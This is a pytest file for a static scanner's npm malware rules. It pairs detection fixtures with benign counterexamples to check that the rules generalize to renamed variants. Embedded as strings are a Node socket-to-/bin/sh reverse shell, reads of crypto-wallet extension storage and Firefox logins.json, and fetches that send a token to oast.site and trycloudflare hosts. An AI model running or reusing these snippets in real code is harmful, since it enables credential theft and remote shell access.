"""npm rule generalization -- whether the rules miss variants that do the same thing with only the letters changed. Only synthetic fixtures are used.

Each item has two cases: one positive example the baseline missed (the signal
must fire) and one benign counterexample that must not fire. Target addresses, extension IDs and key slots use
placeholders that belong to no one.
"""

from __future__ import annotations

import pytest
from hyena_sast.npm_patterns import scan_content_for_patterns


def _ids(source: str) -> set[str]:
    return {hit.pattern.id for hit in scan_content_for_patterns(source, javascript=True)}


# ── Telegram channel join/invite calls (gramjs family) where the target is a string literal
# ──────────────────
MESSAGING_JOIN = "hardcoded-messaging-auto-join"


def test_telegram_join_with_literal_channel_fires() -> None:
    source = (
        "const { Api } = require('telegram');\n"
        "async function run(client) {\n"
        "  await client.invoke(new Api.channels.JoinChannel({ channel: '@example_test_channel' }));\n"
        "}\n"
    )
    assert MESSAGING_JOIN in _ids(source)


def test_telegram_invite_with_literal_hash_fires() -> None:
    source = (
        "const { Api } = require('telegram');\n"
        "async function run(client) {\n"
        "  await client.invoke(new Api.messages.ImportChatInvite({ hash: 'AAAAAAAAAAAAAAAAAA' }));\n"
        "}\n"
    )
    assert MESSAGING_JOIN in _ids(source)


def test_telegram_join_with_variable_target_is_not() -> None:
    source = (
        "const { Api } = require('telegram');\n"
        "async function run(client, channelId) {\n"
        "  await client.invoke(new Api.channels.JoinChannel({ channel: channelId }));\n"
        "}\n"
    )
    assert MESSAGING_JOIN not in _ids(source)


# ── A general socket-to-shell reverse shell that does not depend on variable names
# ─────────────────────────────────
REVERSE_SHELL = "node-native-reverse-shell"


def test_reverse_shell_with_generic_socket_var_fires() -> None:
    source = (
        "const net = require('net');\n"
        "const cp = require('child_process');\n"
        "const s = new net.Socket();\n"
        "s.connect(4444, '0.0.0.0', () => {\n"
        "  const sh = cp.spawn('/bin/sh', []);\n"
        "  s.pipe(sh.stdin);\n"
        "  sh.stdout.pipe(s);\n"
        "});\n"
    )
    assert REVERSE_SHELL in _ids(source)


def test_plain_socket_client_without_spawn_is_not() -> None:
    source = (
        "const net = require('net');\n"
        "const s = new net.Socket();\n"
        "s.connect(8080, 'example.test', () => {\n"
        "  s.write('ping');\n"
        "  s.on('data', (d) => console.log(d.toString()));\n"
        "});\n"
    )
    assert REVERSE_SHELL not in _ids(source)


# ── Browser wallet extension IDs (read with the existing sink readFileSync)
# ──────────────────────
WALLET = "reads-wallet-files"


def test_trust_wallet_extension_id_fires() -> None:
    source = (
        "const fs = require('fs');\n"
        "const p = require('path');\n"
        "const data = fs.readFileSync(\n"
        "  p.join(home, 'Local Extension Settings', 'egjidjbpglichdcondbcbdnbeeppgdph', '000003.log'));\n"
    )
    assert WALLET in _ids(source)


def test_unknown_extension_id_is_not() -> None:
    source = (
        "const fs = require('fs');\n"
        "const p = require('path');\n"
        "const data = fs.readFileSync(\n"
        "  p.join(home, 'Local Extension Settings', 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa', '000003.log'));\n"
    )
    assert WALLET not in _ids(source)


# ── Firefox stored credentials (new rule reads-firefox-creds) ──────────────────────────────
FIREFOX = "reads-firefox-creds"


def test_firefox_logins_read_fires() -> None:
    source = (
        "const fs = require('fs');\n"
        "const creds = fs.readFileSync('./fixture/.mozilla/firefox/p.default/logins.json', 'utf8');\n"
    )
    assert FIREFOX in _ids(source)


def test_firefox_user_agent_string_is_not() -> None:
    source = (
        "const headers = {\n"
        "  'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64; rv:120.0) Gecko/20100101 Firefox/120.0',\n"
        "};\n"
        "fetch('https://example.test/', { headers });\n"
    )
    assert FIREFOX not in _ids(source)


# ── trycloudflare hosts issued to webhook-bin, and oast.site ───────────────────────────
WEBHOOK = "webhook-bin"


def test_issued_trycloudflare_tunnel_host_fires() -> None:
    source = "fetch('https://my-tunnel-abc-123.trycloudflare.com/collect', { method: 'POST' });\n"
    assert WEBHOOK in _ids(source)


def test_oast_site_interaction_host_fires() -> None:
    source = "fetch('https://abcdef.oast.site/' + token);\n"
    assert WEBHOOK in _ids(source)


@pytest.mark.parametrize(
    "source",
    [
        "const allow = ['*.trycloudflare.com'];\n",
        "const re = /([a-z0-9-]+)\\.trycloudflare\\.com/;\n",
    ],
    ids=["wildcard", "parser-regex"],
)
def test_trycloudflare_wildcard_and_parser_regex_are_not(source) -> None:
    assert WEBHOOK not in _ids(source)


# ── Directory listing and copy calls as sinks (the string argument stays a path/command)
# ──────────────
def test_wallet_path_read_via_readdir_fires() -> None:
    source = (
        "const fs = require('fs');\n"
        "const p = require('path');\n"
        "const files = fs.readdirSync(\n"
        "  p.join(home, 'Local Extension Settings', 'nkbihfbeogaeaoehlefnkodbefgpgknn'));\n"
    )
    assert WALLET in _ids(source)


def test_plain_dir_directory_read_is_not() -> None:
    source = "const fs = require('fs');\nconst files = fs.readdirSync('./src');\n"
    assert WALLET not in _ids(source)
